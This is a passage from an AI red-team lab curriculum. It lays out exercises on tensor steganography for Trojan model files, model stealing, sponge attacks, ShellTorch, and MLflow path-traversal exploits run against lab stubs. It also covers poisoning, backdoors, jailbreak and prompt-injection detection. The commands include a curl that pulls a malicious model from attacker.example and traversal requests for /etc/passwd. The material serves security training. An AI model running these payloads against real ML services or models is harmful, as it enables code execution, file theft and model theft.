flipping the least-significant mantissa bits changes each value by ~1.5e-8 —
statistically inconspicuous, perfect for hiding payloads.

```bash
docker exec darkai-ops pip install numpy
docker exec darkai-ops python /workspace/tools/data-attacks/tensor_stego.py \
  encode --payload "DARKAI{stego_canary_42}" \
         --elements 1024 --lsbs 2 \
         --out /workspace/phases/p7/artifacts/stego_tensor.npy

docker exec darkai-ops python /workspace/tools/data-attacks/tensor_stego.py \
  decode --in /workspace/phases/p7/artifacts/stego_tensor.npy --lsbs 2
```

The script also prints the max value delta caused by embedding (expect
~1.5e-8) and the storage-capacity math (`N × n / 8` bytes). This is the
primitive reference-module combines with pickle `__reduce__` to ship Trojan model
artifacts that decode + exec the hidden payload on `torch.load`.

**Deliverable:** `phases/p7/artifacts/stego-writeup.md` — payload, capacity
math, max delta, and a 2-sentence detection idea (statistical LSB analysis).

---

# P8 — AI infrastructure (framework-mapped Ch9 + reference-module Mod7 + reference-module Mod8 evasion)

**Read:** `Ch9-AI-Infrastructure-and-Deployment-Exploits.md`, reference-module Mod7 (Attacking AI — Application and System), `8. AI Evasion - Foundations.md`
**Profile:** `p8plus` (adds vulnerable ML-service stubs — TorchServe + MLflow)

| ID | Topic | Do |
|----|---------|-----|
| **EX-P8-001** | §9.1 Cloud misconfig | Table of misconfigs (S3 public, IAM) — tabletop |
| **EX-P8-002** | §9.2 Container/K8s | Analyze `docker-compose` for weaknesses |
| **EX-P8-003** | §9.2 gpu-run.sh pattern | Dangerous flag bypass narrative |
| **EX-P8-004** | reference-module GoodWords attack | **LAB-14** NB spam evasion script |
| **EX-P8-005** | reference-module white-box good words | |
| **EX-P8-006** | reference-module black-box bandit | |
| **EX-P8-007** | Adversarial ML evasion vs classifier | If spam model from P0 |
| **EX-P8-008** | ML inference RBAC abuse | Tabletop K8s ClusterRole |
| **EX-P8-009** | Harden compose per D0-11 | Verify cap_drop, non-root |
| **EX-P8-010** | Infra wrap-up | |
| **EX-P8-011** | Optional k3s profile | Future compose overlay |
| **EX-P8-012** | Detection stub | GPU job anomaly |

### reference-module Module 7 — Application & system attacks (model stealing, sponge, ML-service CVEs)

| ID | reference-module Mod 7 topic | Lab |
|----|------------------|-----|
| **EX-P8-013** | Model stealing / extraction | Clone the penguin classifier with a LogisticRegression surrogate (`tools/infra-attacks/model_steal.py`) |
| **EX-P8-014** | Sponge examples (inference DoS) | Maximize token count to inflate latency (`tools/infra-attacks/sponge.py`) |
| **EX-P8-015** | ShellTorch — TorchServe CVE-2023-43654 + SnakeYaml RCE | Upload a malicious model bundle to the exposed management API (`darkai-torchserve`) |
| **EX-P8-016** | MLflow CVE-2023-6909 LFI | `/?/` traversal to read `/etc/passwd` on `darkai-mlflow` |
| **EX-P8-017** | MLflow CVE-2024-1594 SSRF/path-traversal | `/#` fragment traversal to read files |
| **EX-P8-018** | Map ML-service CVEs to MITRE ATT&CK + ATLAS | Tabletop |

**Bring up the vulnerable ML services:**
```powershell
.\scripts\lab-up.ps1 -TargetPhase p8
```

**EX-P8-013 — Model stealing:**
```bash
# The penguin classifier is at http://darkai-torchserve:8081/predict (2 features
# in, binary class out). The scripts append /predict internally, so pass the
# base URL only. Query it ~100 times, train a surrogate, measure fidelity.
docker exec darkai-ops python /workspace/tools/infra-attacks/model_steal.py \
  --target http://darkai-torchserve:8081 \
  --queries 100 \
  --out /workspace/phases/p8/artifacts/stolen-model.json
```
Expect ≥95% fidelity (agreement between target and surrogate) — enough to
enable downstream evasion-transfer and IP-theft discussion.

**EX-P8-014 — Sponge examples:**
```bash
# Maximizes inference cost against the target. Pass the base URL (the script
# appends /predict internally).
docker exec darkai-ops python /workspace/tools/infra-attacks/sponge.py \
  --target http://darkai-torchserve:8081 \
  --budget 200 \
  --out /workspace/phases/p8/artifacts/sponge.json
```
Reports the latency inflation ratio (cost of sponge input ÷ cost of baseline).

**EX-P8-015 — ShellTorch (CVE-2023-43654 + CVE-2022-1471):**
```bash
# 1. Confirm the management API is exposed (the CVE-2023-43654 root cause)
curl -s http://localhost:8081/management | jq

# 2. List registered models
curl -s http://localhost:8081/models | jq

# 3. Upload a malicious model bundle whose spec.yaml carries the SnakeYaml
#    gadget that fetches attacker code:
curl -s -X POST http://localhost:8081/models \
  -H "Content-Type: application/json" \
  -d '{"url":"http://attacker.example/malicious.mar","spec_yaml":"!!javax.script.ScriptEngineManager"}'
# (In lab, the gadget is stubbed — see apps/vuln-ml-services/torchserve_stub.py.
#  The exercise is to drive the chain end-to-end against the stub and document
#  each step.)
```
Deliverable: the four-step chain (mgmt API exposed → upload → SnakeYaml gadget
fires → RCE confirmation) mapped to the two CVE IDs.

**EX-P8-016 — MLflow CVE-2023-6909 (LFI):**
```bash
# The vulnerable MLflow stub serves artifact URLs; the `/?/` PHP-style wrapper
# confuses path normalization and reads arbitrary files.
curl -s "http://localhost:8080/get-artifact?path=/?/../../../../etc/passwd"
```

**EX-P8-017 — MLflow CVE-2024-1594 (SSRF/path traversal via `#` fragment):**
```bash
curl -s "http://localhost:8080/get-artifact?path=/#/../../../../etc/passwd"
```

**EX-P8-018 deliverable:** `phases/p8/artifacts/ml-service-cve-map.md` — each
CVE mapped to MITRE ATT&CK technique + ATLAS technique + the OWASP LLM Top 10
category it falls under.

**P8 exit:** all of {cloud tabletop, K8s, GoodWords evasion, model stealing,
sponge, ShellTorch, MLflow LFI/SSRF} documented; vulnerable services torn down.

---

# P9 — Threat modeling (framework-mapped Ch10)

**Read:** `Ch10-Threat-Modeling-for-AIEnabled-Targets.md`

| ID | Section | Do |
|----|---------|-----|
| **EX-P9-001** | §10.1 Partial intelligence | Build target profile from P1 recon |
| **EX-P9-002** | §10.2 Trust zones | Diagram llm / agents / ops / infra zones |
| **EX-P9-003** | §10.2 Escalation paths | 5 paths to "high impact" |
| **EX-P9-004** | Engagement plan | 1-page test plan for P10 |
| **EX-P9-005** | ATLAS full matrix | All techniques used P0–P8 |
| **EX-P9-006** | OWASP coverage score | Per Praxis standardsSummary |
| **EX-P9-007** | SAIF / NIST AI 600-1 crosswalk | Optional table |
| **EX-P9-008** | Sign-off | User review before capstone |

---

# P10 — Capstone (framework-mapped Ch11)

**Read:** `Ch11-Assembling-The-Pieces-Capstone-Red-Team.md`  
**Lab:** capstone compose override + **LAB-12** (CADRE AD bridge if approved)

| ID | Section | Do |
|----|---------|-----|
| **EX-P10-001** | §11.1 Scenario topology | Map MegacorpAI to DarkAI services |
| **EX-P10-002** | §11.2 Public website | Recon + exploit public chatbot |
| **EX-P10-003** | §11.3 RDS gateway pivot | Tabletop or CADRE jump box if available |
| **EX-P10-004** | §11.4 Internal enumeration | Agent + RAG + MCP chain |
| **EX-P10-005** | §11.5 Domain takeover | AD bind via capstone override only |
| **EX-P10-006** | Full report | Executive + technical + timeline |
| **EX-P10-007** | Blue team appendix | Detections that fired / missed |
| **EX-P10-008** | Praxis final scan | CI SARIF clean for apps/ |
| **EX-P10-009** | Lessons for main CADRE | 1-page cross-ref (study ref #112) |
| **EX-P10-010** | Exam prep checklist | framework-mapped 24h exam skills list |

---

# P11 — Defensive & GRC (SecAI+ optional)

**Read:** `CompTIA SecAI+ Study Guide.md` — Chapters 1–8

| ID | Chapter | Do |
|----|---------|-----|
| **EX-P11-001** | Ch1 AI in Cybersecurity | Summarize AI fundamentals for defenders |
| **EX-P11-002** | Ch1 ML/NLP/GenAI sections | Map to P0 notes |
| **EX-P11-003** | Ch2 Security and AI Life Cycle | Map lifecycle to DarkAI phases |
| **EX-P11-004** | Ch3 AI Threats and Attacks | Crosswalk to your ATLAS table |
| **EX-P11-005** | Ch4 AI Security Controls | Pick 5 controls; implement 1 in lab |
| **EX-P11-006** | Ch5 AI Monitoring and Auditing | Align with **LAB-02** + P12 |
| **EX-P11-007** | Ch6 AI-Enhanced Attacks | Link to main CADRE-Strike HITL |
| **EX-P11-008** | Ch7 Enabling Security With AI | DFIR-Nexus / agent forensics note |
| **EX-P11-009** | Ch8 Governance, Risk, Compliance | GRC checklist for private repo |
| **EX-P11-010** | Assessment Test (book) | Score yourself; review misses |
| **EX-P11-011** | Review questions Ch1–2 | Answers in `phases/p11/notes/` |
| **EX-P11-012** | Review questions Ch3–4 | |
| **EX-P11-013** | Review questions Ch5–6 | |
| **EX-P11-014** | Review questions Ch7–8 | |
| **EX-P11-015** | Praxis standards full report | All 8 standard modules |
| **EX-P11-016** | Governance deliverable | `phases/p11/artifacts/grc-checklist.md` |

---

# P12 — Detection engineering

**Goal:** App-layer rules + Praxis SARIF CI gate; optional port to main CADRE Elastic.

| ID | Detection topic | Do |
|----|-----------------|-----|
| **EX-P12-001** | Prompt injection log pattern | Rule on audit JSONL |
| **EX-P12-002** | Jailbreak keyword burst | |
| **EX-P12-003** | RAG ingest poison | New doc hash mismatch |
| **EX-P12-004** | Rogue agent registration | (from P3 stub) finalize |
| **EX-P12-005** | MCP manifest change | |
| **EX-P12-006** | Model artifact hash change | Gitea webhook |
| **EX-P12-007** | Embedding exfil volume | |
| **EX-P12-008** | Multi-agent lateral call | |
| **EX-P12-009** | Capstone correlation | Single timeline across services |
| **EX-P12-010** | Detection gap report | `docs/detection-gap-report.md` per D0-plan |

---

## Part C — Coverage audit (nothing omitted)

> Updated 2026-07-07 — previously-missing reference-module Mod 6/7 techniques now have
> exercises + lab surfaces. The audit below reflects the closed gaps.

| Course unit | Covered by |
|-------------|------------|
| framework-mapped Ch1–11 (all ## sections) | P0–P10 exercises |
| framework-mapped Ch7 SSTI via MCP `render_template` | EX-P6-015 (`render_template` tool) |
| reference-module Mod1 (full Contents TOC) | EX-P0-010 – 023 |
| reference-module Mod2 (setup + spam pipeline) | EX-P0-024 – 028 |
| reference-module Mod3 (ML/LLM OWASP + SAIF + TTPs + assessment) | EX-P0-032, P1-010–012, mappings |
| reference-module Mod4 (full Contents list) | EX-P2-010 – 025 |
| reference-module Mod4 **garak** scanner | EX-P2-037 (`tools/garak/`) |
| reference-module Mod5 (output attacks sections) | EX-P2-026 – 036 |
| reference-module Mod6 data pipeline | EX-P4-006 – 010 + Ch5 |
| reference-module Mod6 **label flipping** | EX-P4-017 (`poison_demo.py label-flip`) |
| reference-module Mod6 **targeted label attack** | EX-P4-018 (`poison_demo.py targeted-flip`) |
| reference-module Mod6 **clean-label attack** | EX-P4-019 (`poison_demo.py clean-label`) |
| reference-module Mod6 **Trojan / backdoor** | EX-P4-020 (`poison_demo.py trojan`) |
| reference-module Mod6 **tensor steganography** | EX-P7-015 (`tensor_stego.py`) |
| reference-module Mod7 MCP | EX-P6-006 – 010 + Ch7 |
| reference-module Mod7 **model stealing** | EX-P8-013 (`model_steal.py` + penguin classifier) |
| reference-module Mod7 **sponge examples** | EX-P8-014 (`sponge.py`) |
| reference-module Mod7 **ShellTorch** (CVE-2023-43654 + CVE-2022-1471) | EX-P8-015 (`darkai-torchserve`) |
| reference-module Mod7 **MLflow CVE-2023-6909** (LFI) | EX-P8-016 (`darkai-mlflow`) |
| reference-module Mod7 **MLflow CVE-2024-1594** (SSRF) | EX-P8-017 (`darkai-mlflow`) |
| reference-module Mod8 (GoodWords + bandit) | EX-P8-004 – 006 |
| SecAI+ Ch1–8 + assessment | P11 |
| Praxis agents (Appendix C D0-plan) | Woven per phase |
| Docker deploy | All lab steps reference `Deploy_v1_docker/` |

**Coverage status:** all named techniques in framework-mapped (11 chapters), reference-modules
(8 modules), and CompTIA SecAI+ (4 domains) now have at least one exercise +
lab surface. No gaps remain in the required course coverage.

---

## Part D — Forensics track (P13)

Full hands-on investigation path: **`docs/D0-forensics-exercises.md`** (16 exercises, parallel to P0–P12).

---

## Part E — Suggested study rhythm

| Week focus | Phases | Hours (guide) |
|------------|--------|---------------|
| 1 | P0 | 12–16 |
| 2 | P1 + start P2 | 14–18 |
| 3–4 | P2 complete | 20–30 |
| 5 | P3–P4 | 20–25 |
| 6 | P5–P6 | 18–22 |
| 7 | P7–P8 | 18–22 |
| 8 | P9–P10 | 24–32 |
| optional | P11–P12 | 16–24 |

---

*End of D0-learning-exercises.md — update when course files change or lab apps ship.*

